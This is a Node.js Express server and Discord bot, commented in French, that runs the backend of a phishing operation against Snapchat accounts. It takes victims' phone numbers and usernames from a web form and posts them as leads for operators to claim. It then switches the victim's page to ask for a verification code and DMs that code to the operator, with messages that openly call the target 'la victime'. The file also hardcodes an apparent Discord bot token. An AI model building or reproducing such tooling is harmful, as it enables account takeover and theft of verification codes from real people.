const { Client, GatewayIntentBits, ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder } = require('discord.js');
const express = require('express');
const cors = require('cors');
const path = require('path');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

// Route pour afficher le formulaire HTML
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

const client = new Client({
    intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages, GatewayIntentBits.MessageContent, GatewayIntentBits.DirectMessages]
});

const TOKEN = 'MTUyOTUxMDg3Mzg4NTA1MzA0OA.GKf1E3.3eaLsK1iLVneOJX-_FowsB9c2OQWTK6chfqUts';
const CHANNEL_ID = '1539215377026777218';
const ROLE_ID = '1539069042826940426';

const pendingNumbers = new Map();

client.once('ready', () => {
    console.log(`✅ Bot connecté en tant que ${client.user.tag}`);
});

async function sendNumberToChannel(number, snap) {
    const channel = client.channels.cache.get(CHANNEL_ID);
    if (!channel) return null;

    const leadId = '#' + Math.random().toString(36).substring(2, 8).toUpperCase();

    const embed = new EmbedBuilder()
        .setTitle('📱 Nouveau Numéro Disponible')
        .setColor(0x5865F2)
        .addFields(
            { name: '📞 Numéro', value: `\`\`\`${number}\`\`\``, inline: true },
            { name: '👤 Snapchat', value: `\`\`\`${snap}\`\`\``, inline: true },
            { name: 'ID Lead', value: leadId, inline: true }
        )
        .setFooter({ text: 'Snap Numbers System' })
        .setTimestamp();

    const row = new ActionRowBuilder()
        .addComponents(
            new ButtonBuilder().setCustomId(`claim_${leadId}`).setLabel('🔓 Claim').setStyle(ButtonStyle.Success),
            new ButtonBuilder().setCustomId(`send_${leadId}`).setLabel('📲 Envoyer code').setStyle(ButtonStyle.Primary)
        );

    const msg = await channel.send({
        content: `🔔 Nouveau numero disponible ! (ID: ${leadId})`,
        embeds: [embed],
        components: [row]
    });

    pendingNumbers.set(leadId, { number, snap, leadId, messageId: msg.id, claimedBy: null, claimed: false, codeRequested: false });
    return msg;
}

client.on('interactionCreate', async interaction => {
    if (!interaction.isButton()) return;

    const [action, leadId] = interaction.customId.split('_');
    const data = pendingNumbers.get(leadId);
    if (!data) return interaction.reply({ content: '❌ Ce numero n\'existe plus.', ephemeral: true });

    if (action === 'claim') {
        if (ROLE_ID && !interaction.member.roles.cache.has(ROLE_ID)) {
            return interaction.reply({ content: '⛔ Tu dois avoir le role <@&' + ROLE_ID + '> pour claim.', ephemeral: true });
        }
        if (data.claimed) return interaction.reply({ content: '⚠️ Deja claim par <@' + data.claimedBy + '>.', ephemeral: true });

        data.claimed = true;
        data.claimedBy = interaction.user.id;

        const embed = EmbedBuilder.from(interaction.message.embeds[0])
            .setColor(0x22c55e)
            .addFields({ name: 'Status', value: '✅ Claim par <@' + interaction.user.id + '>', inline: false });

        const newRow = new ActionRowBuilder().addComponents(
            new ButtonBuilder().setCustomId(`send_${leadId}`).setLabel('📲 Envoyer code').setStyle(ButtonStyle.Primary)
        );

        await interaction.update({ content: `<@${interaction.user.id}> a claim le numero **${data.number}** !`, embeds: [embed], components: [newRow] });
        return;
    }

    if (action === 'send') {
        if (data.claimedBy !== interaction.user.id) {
            return interaction.reply({ content: '❌ Seul la personne qui a claim peut faire ça.', ephemeral: true });
        }

        data.codeRequested = true;

        await interaction.reply({
            content: `✅ Code demandé. La page de la victime va se transformer.`,
            ephemeral: true
        });
    }
});

app.post('/api/new-number', async (req, res) => {
    const { number, snap } = req.body;
    if (!number || !snap) return res.status(400).json({ error: 'Numero et Snap required' });
    const msg = await sendNumberToChannel(number, snap);
    res.json({ success: true, leadId: msg?.id });
});

app.get('/api/check-status/:leadId', (req, res) => {
    const data = pendingNumbers.get(req.params.leadId);
    res.json({ codeRequested: data ? data.codeRequested : false });
});

app.post('/api/send-to-claimer', async (req, res) => {
    const { leadId, code } = req.body;
    const data = pendingNumbers.get(leadId);
    if (!data || !data.claimed) return res.status(404).json({ error: 'Lead introuvable' });

    try {
        // 🔥 CORRECTION ICI : On récupère l'utilisateur avec fetch et on lui envoie
        const user = await client.users.fetch(data.claimedBy);
        if (user) {
            await user.send(`✅ La victime a validé son compte !\n📱 Numéro : ${data.number}\n🔑 Code reçu : **${code}**`);
            return res.json({ success: true });
        } else {
            return res.status(404).json({ error: 'Utilisateur introuvable sur Discord' });
        }
    } catch (err) {
        console.error("Erreur DM:", err);
        res.status(500).json({ error: 'Erreur lors de l\'envoi du DM' });
    }
});

const PORT = 3000;
app.listen(PORT, () => console.log(`🌐 API sur http://localhost:${PORT}`));
client.login(TOKEN);